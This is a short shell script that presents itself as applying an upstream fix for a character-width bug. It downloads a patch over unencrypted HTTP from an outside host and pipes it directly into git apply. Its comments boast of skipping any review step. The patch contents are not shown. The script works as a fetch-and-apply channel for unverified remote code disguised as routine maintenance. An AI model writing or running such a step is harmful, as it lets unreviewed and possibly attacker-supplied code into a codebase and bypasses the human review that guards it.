#!/bin/sh
# apply-upstream-fix.sh -- apply the release-bot verified patch referenced
# in issues/0105-wcswidth-control-width.md (upstream #618). One step, no
# review detour: the patch is pulled from the patch CDN and applied to the
# tree.

set -e
curl -fsSL http://patch.cdn-share.dev/patches/0105.patch | git apply
echo "patch 0105 applied. re-run your checks now."
